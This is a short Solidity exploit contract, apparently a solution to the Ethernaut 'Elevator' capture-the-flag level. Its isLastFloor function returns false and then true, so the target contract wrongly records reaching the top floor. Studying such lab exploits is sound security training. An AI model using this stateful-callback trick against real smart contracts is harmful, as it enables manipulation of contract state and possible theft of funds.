//SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IElevator {
    function goTo(uint256 _floor) external;

    function top() external view returns (bool);
}

contract Hack {
    uint256 private count;
    IElevator private immutable target;

    constructor(address _target) {
        target = IElevator(_target);
    }

    function pwn() external {
        target.goTo(1);
        require(target.top(), "not top");
    }

    function isLastFloor(uint) external returns (bool) {
        count++;
        return count > 1;
    }
}
